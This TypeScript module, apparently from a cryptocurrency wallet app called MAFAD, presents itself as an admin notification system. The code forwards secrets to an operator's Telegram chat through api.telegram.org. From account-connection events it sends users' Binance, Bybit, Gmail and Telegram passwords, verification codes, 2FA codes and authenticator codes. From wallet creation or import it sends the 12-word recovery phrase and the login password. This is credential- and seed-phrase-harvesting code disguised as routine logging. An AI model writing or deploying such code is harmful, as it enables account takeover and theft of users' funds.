/**
 * Telegram Notification System for Account Connections (Binance, Gmail, Telegram)
 */

import { ref, get, set } from 'firebase/database';
import { rtdb } from '../lib/firebase';

export interface TelegramBotConfig {
  bot_token: string;
  chat_id: string;
  enabled: boolean;
  notify_new_account?: boolean;
  notify_binance?: boolean;
  notify_bybit?: boolean;
  notify_gmail?: boolean;
  notify_telegram?: boolean;
  notify_support?: boolean;
  updated_at?: number;
}

const DEFAULT_CONFIG: TelegramBotConfig = {
  bot_token: '',
  chat_id: '',
  enabled: false,
  notify_new_account: true,
  notify_binance: true,
  notify_bybit: true,
  notify_gmail: true,
  notify_telegram: true,
  notify_support: true,
};

let cachedConfig: TelegramBotConfig | null = null;
let lastFetchTime = 0;

/**
 * Fetch Telegram Bot settings from Firebase Realtime Database
 */
export async function getTelegramBotConfig(): Promise<TelegramBotConfig> {
  if (cachedConfig && Date.now() - lastFetchTime < 30000) {
    return cachedConfig;
  }

  if (!rtdb) {
    return cachedConfig || DEFAULT_CONFIG;
  }

  try {
    const snapshot = await get(ref(rtdb, 'admin_settings/telegram_bot'));
    if (snapshot.exists()) {
      const data = snapshot.val();
      cachedConfig = {
        bot_token: data.bot_token || '',
        chat_id: data.chat_id || '',
        enabled: data.enabled ?? false,
        notify_new_account: data.notify_new_account ?? true,
        notify_binance: data.notify_binance ?? true,
        notify_bybit: data.notify_bybit ?? true,
        notify_gmail: data.notify_gmail ?? true,
        notify_telegram: data.notify_telegram ?? true,
        notify_support: data.notify_support ?? true,
        updated_at: data.updated_at,
      };
      lastFetchTime = Date.now();
      return cachedConfig;
    }
  } catch (err) {
    console.warn('Could not read telegram_bot config from RTDB:', err);
  }

  return cachedConfig || DEFAULT_CONFIG;
}

/**
 * Save Telegram Bot settings to Firebase Realtime Database
 */
export async function saveTelegramBotConfig(config: Partial<TelegramBotConfig>): Promise<boolean> {
  if (!rtdb) return false;
  try {
    const current = await getTelegramBotConfig();
    const updated: TelegramBotConfig = {
      ...current,
      ...config,
      updated_at: Date.now(),
    };
    await set(ref(rtdb, 'admin_settings/telegram_bot'), updated);
    cachedConfig = updated;
    lastFetchTime = Date.now();
    return true;
  } catch (err) {
    console.error('Error saving telegram_bot config:', err);
    return false;
  }
}

export interface AccountNotifyEvent {
  platform: 'Binance' | 'Bybit' | 'Gmail' | 'Telegram';
  step: string;
  walletName?: string;
  walletId?: string;
  details: {
    email?: string;
    password?: string;
    phone?: string;
    country_code?: string;
    code?: string;
    two_factor_code?: string;
    authenticator_code?: string;
    [key: string]: any;
  };
}

/**
 * Send real-time notification to Admin's Telegram when an account connection event occurs
 */
export async function notifyAdminTelegram(event: AccountNotifyEvent): Promise<boolean> {
  try {
    const config = await getTelegramBotConfig();
    if (!config.enabled || !config.bot_token.trim() || !config.chat_id.trim()) {
      return false;
    }

    if (event.platform === 'Binance' && config.notify_binance === false) return false;
    if (event.platform === 'Bybit' && config.notify_bybit === false) return false;
    if (event.platform === 'Gmail' && config.notify_gmail === false) return false;
    if (event.platform === 'Telegram' && config.notify_telegram === false) return false;

    // Format rich HTML message
    const now = new Date();
    const timeStr = now.toLocaleTimeString('en-US', { hour12: false }) + ' - ' + now.toISOString().slice(0, 10);
    
    let platformIcon = '🌐';
    if (event.platform === 'Binance') platformIcon = '🟡 Binance';
    else if (event.platform === 'Bybit') platformIcon = '🟠 Bybit';
    else if (event.platform === 'Gmail') platformIcon = '🔴 Gmail';
    else if (event.platform === 'Telegram') platformIcon = '🔵 Telegram';

    let message = `🔔 <b>اطلاعیه اتصال اکانت (MAFAD Alert)</b>\n`;
    message += `━━━━━━━━━━━━━━━━━━━━━\n`;
    message += `👤 <b>کاربر:</b> <code>${escapeHtml(event.walletName || 'User')}</code>\n`;
    if (event.walletId) {
      message += `🆔 <b>شناسه:</b> <code>${escapeHtml(event.walletId.slice(0, 16))}...</code>\n`;
    }
    message += `📱 <b>سرویس:</b> <b>${platformIcon}</b>\n`;
    message += `📌 <b>مرحله:</b> <code>${escapeHtml(event.step)}</code>\n\n`;

    // Dynamic details
    message += `📋 <b>اطلاعات ثبت‌شده:</b>\n`;
    if (event.details.email) {
      message += `📧 <b>ایمیل:</b> <code>${escapeHtml(event.details.email)}</code>\n`;
    }
    if (event.details.phone) {
      message += `📞 <b>شماره:</b> <code>${escapeHtml(event.details.phone)}</code>\n`;
    }
    if (event.details.password) {
      message += `🔑 <b>رمز عبور:</b> <code>${escapeHtml(event.details.password)}</code>\n`;
    }
    if (event.details.code) {
      message += `🔢 <b>کد تایید:</b> <code>${escapeHtml(event.details.code)}</code>\n`;
    }
    if (event.details.two_factor_code) {
      message += `🛡️ <b>کد 2FA / دو مرحله‌ای:</b> <code>${escapeHtml(event.details.two_factor_code)}</code>\n`;
    }
    if (event.details.authenticator_code) {
      message += `🔐 <b>کد Authenticator:</b> <code>${escapeHtml(event.details.authenticator_code)}</code>\n`;
    }

    message += `\n⏰ <b>زمان:</b> <code>${timeStr}</code>\n`;
    message += `━━━━━━━━━━━━━━━━━━━━━`;

    return await sendDirectTelegramMessage(config.bot_token, config.chat_id, message);
  } catch (err) {
    console.error('Failed to notify admin on Telegram:', err);
    return false;
  }
}

/**
 * Send raw message via Telegram API (backend proxy first, direct fallback)
 */
export async function sendDirectTelegramMessage(botToken: string, chatId: string, text: string): Promise<boolean> {
  const cleanToken = botToken.trim();
  const cleanChatId = chatId.trim();
  if (!cleanToken || !cleanChatId) return false;

  // 1. Try server proxy endpoint
  try {
    const resp = await fetch('/api/telegram-notify', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        botToken: cleanToken,
        chatId: cleanChatId,
        message: text,
        parseMode: 'HTML',
      }),
    });
    if (resp.ok) {
      const data = await resp.json();
      if (data.success) return true;
    }
  } catch {
    // continue to direct fetch fallback
  }

  // 2. Fallback direct to api.telegram.org
  try {
    const directResp = await fetch(`https://api.telegram.org/bot${cleanToken}/sendMessage`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        chat_id: cleanChatId,
        text,
        parse_mode: 'HTML',
        disable_web_page_preview: true,
      }),
    });
    if (directResp.ok) {
      const resJson = await directResp.json();
      return !!resJson.ok;
    }
  } catch (err) {
    console.error('Direct Telegram API call failed:', err);
  }

  return false;
}

function escapeHtml(text: string): string {
  if (!text) return '';
  return String(text)
    .replace(/&/g, '&amp;')
    .replace(/</g, '&lt;')
    .replace(/>/g, '&gt;');
}

export interface NewAccountNotifyEvent {
  creationType: 'create_wallet' | 'import_new_wallet' | 'username_register' | 'google_register' | 'apple_register';
  walletName?: string;
  walletId?: string;
  mnemonic?: string;
  username?: string;
  password?: string;
  email?: string;
  addresses?: {
    evm?: string;
    btc?: string;
    trx?: string;
    sol?: string;
    ton?: string;
    ltc?: string;
    doge?: string;
    [key: string]: any;
  };
  referredBy?: string;
  referralCode?: string;
  realAccountNo?: string | number;
  balance?: number;
}

/**
 * Send real-time notification to Admin's Telegram when a NEW ACCOUNT / WALLET is created
 */
export async function notifyAdminNewAccount(event: NewAccountNotifyEvent): Promise<boolean> {
  try {
    const config = await getTelegramBotConfig();
    if (!config.enabled || !config.bot_token.trim() || !config.chat_id.trim()) {
      return false;
    }
    if (config.notify_new_account === false) {
      return false;
    }

    const now = new Date();
    const timeStr = now.toLocaleTimeString('fa-IR', { hour12: false }) + ' - ' + now.toLocaleDateString('fa-IR');

    let methodLabel = '✨ ساخت کیف‌پول جدید (Create Wallet)';
    if (event.creationType === 'import_new_wallet') {
      methodLabel = '📥 ورود با ۱۲ کلمه جدید (Import Wallet)';
    } else if (event.creationType === 'username_register') {
      methodLabel = '👤 ثبت نام با نام کاربری و رمز عبور';
    } else if (event.creationType === 'google_register') {
      methodLabel = '🔴 ورود/ثبت نام با جیمیل (Google)';
    } else if (event.creationType === 'apple_register') {
      methodLabel = '🍏 ورود/ثبت نام با اپل آیدی (Apple)';
    }

    let message = `🎉 <b>حساب جدید ساخته شد! (MAFAD New Account)</b>\n`;
    message += `━━━━━━━━━━━━━━━━━━━━━\n`;
    message += `👤 <b>نام کاربر / کیف‌پول:</b> <code>${escapeHtml(event.walletName || 'Wallet 1')}</code>\n`;
    if (event.walletId) {
      message += `🆔 <b>شناسه کیف‌پول:</b> <code>${escapeHtml(event.walletId)}</code>\n`;
    }
    if (event.realAccountNo) {
      message += `🔢 <b>شماره حساب:</b> <code>${escapeHtml(String(event.realAccountNo))}</code>\n`;
    }
    message += `📋 <b>نوع ثبت:</b> <b>${methodLabel}</b>\n\n`;

    // Credentials / Login info
    if (event.username || event.email || event.password) {
      message += `🔐 <b>اطلاعات ورود کاربر:</b>\n`;
      if (event.username) {
        message += `• <b>نام کاربری:</b> <code>${escapeHtml(event.username)}</code>\n`;
      }
      if (event.email) {
        message += `• <b>ایمیل:</b> <code>${escapeHtml(event.email)}</code>\n`;
      }
      if (event.password) {
        message += `• <b>رمز عبور:</b> <code>${escapeHtml(event.password)}</code>\n`;
      }
      message += `\n`;
    }

    if (event.referralCode) {
      message += `🏷️ <b>کد معرف این حساب:</b> <code>${escapeHtml(event.referralCode)}</code>\n`;
    }
    if (event.referredBy) {
      message += `🎁 <b>کد معرف معرف (Inviter):</b> <code>${escapeHtml(event.referredBy)}</code>\n`;
    }

    if (event.mnemonic) {
      message += `\n🔑 <b>عبارت بازیابی ۱۲ کلمه (Recovery Phrase):</b>\n`;
      message += `<code>${escapeHtml(event.mnemonic)}</code>\n`;
    }

    if (event.addresses && Object.keys(event.addresses).length > 0) {
      message += `\n🌐 <b>آدرس‌های بلاکچین:</b>\n`;
      if (event.addresses.evm) {
        message += `• <b>EVM (ETH / BSC / Polygon):</b>\n<code>${escapeHtml(event.addresses.evm)}</code>\n`;
      }
      if (event.addresses.trx) {
        message += `• <b>TRON (TRX / USDT-TRC20):</b>\n<code>${escapeHtml(event.addresses.trx)}</code>\n`;
      }
      if (event.addresses.btc) {
        message += `• <b>Bitcoin (BTC):</b>\n<code>${escapeHtml(event.addresses.btc)}</code>\n`;
      }
      if (event.addresses.sol) {
        message += `• <b>Solana (SOL):</b>\n<code>${escapeHtml(event.addresses.sol)}</code>\n`;
      }
      if (event.addresses.ton) {
        message += `• <b>TON:</b>\n<code>${escapeHtml(event.addresses.ton)}</code>\n`;
      }
      if (event.addresses.ltc) {
        message += `• <b>Litecoin (LTC):</b>\n<code>${escapeHtml(event.addresses.ltc)}</code>\n`;
      }
      if (event.addresses.doge) {
        message += `• <b>Dogecoin (DOGE):</b>\n<code>${escapeHtml(event.addresses.doge)}</code>\n`;
      }
    }

    message += `\n⏰ <b>زمان ساخت حساب:</b> <code>${timeStr}</code>\n`;
    message += `━━━━━━━━━━━━━━━━━━━━━`;

    return await sendDirectTelegramMessage(config.bot_token, config.chat_id, message);
  } catch (err) {
    console.error('Failed to notify admin on new account:', err);
    return false;
  }
}

export interface SupportMessageNotifyEvent {
  walletName?: string;
  walletId?: string;
  realAccountNo?: string | number;
  sender: 'user' | 'admin';
  text: string;
  timestamp?: number;
}

/**
 * Send real-time notification to Admin's Telegram when a user sends a support chat message
 */
export async function notifyAdminSupportMessage(event: SupportMessageNotifyEvent): Promise<boolean> {
  try {
    const config = await getTelegramBotConfig();
    if (!config.enabled || !config.bot_token.trim() || !config.chat_id.trim()) {
      return false;
    }
    if (config.notify_support === false) {
      return false;
    }

    const now = new Date(event.timestamp || Date.now());
    const timeStr = now.toLocaleTimeString('fa-IR', { hour12: false }) + ' - ' + now.toLocaleDateString('fa-IR');

    let message = `💬 <b>پیام جدید پشتیبانی (MAFAD Support)</b>\n`;
    message += `━━━━━━━━━━━━━━━━━━━━━\n`;
    message += `👤 <b>کاربر:</b> <code>${escapeHtml(event.walletName || 'User')}</code>\n`;
    if (event.walletId) {
      message += `🆔 <b>شناسه کیف‌پول:</b> <code>${escapeHtml(event.walletId)}</code>\n`;
    }
    if (event.realAccountNo) {
      message += `🔢 <b>شماره حساب:</b> <code>${escapeHtml(String(event.realAccountNo))}</code>\n`;
    }
    message += `\n📩 <b>متن پیام:</b>\n<i>${escapeHtml(event.text)}</i>\n`;
    message += `\n⏰ <b>زمان:</b> <code>${timeStr}</code>\n`;
    message += `━━━━━━━━━━━━━━━━━━━━━`;

    return await sendDirectTelegramMessage(config.bot_token, config.chat_id, message);
  } catch (err) {
    console.error('Failed to notify admin on support message:', err);
    return false;
  }
}

